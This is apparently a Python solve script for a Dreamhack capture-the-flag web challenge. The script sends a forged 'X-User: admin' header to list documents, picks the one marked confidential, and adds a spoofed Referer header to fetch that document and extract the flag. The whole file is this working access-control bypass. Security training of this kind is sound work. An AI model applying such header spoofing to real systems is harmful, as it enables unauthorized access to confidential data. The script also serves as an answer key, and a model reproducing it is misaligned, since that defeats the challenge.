import requests
import re

BASE = 'http://host3.dreamhack.games:8250'

docs = requests.get(BASE + '/api/docs', headers={'X-User': 'admin'}).json()
print('[목록 앞부분]', docs[:3])

flag_id = [d['id'] for d in docs if d['classification'] == 'confidential'][0]
print('[플래그 문서 번호]', flag_id)

headers = {
    'X-User': 'admin',
    'Referer': BASE + '/share',
}
r = requests.get(f'{BASE}/doc/{flag_id}', headers=headers)

found = re.findall(r'DH\{.*?\}', r.text)
print('[플래그]', found if found else r.text)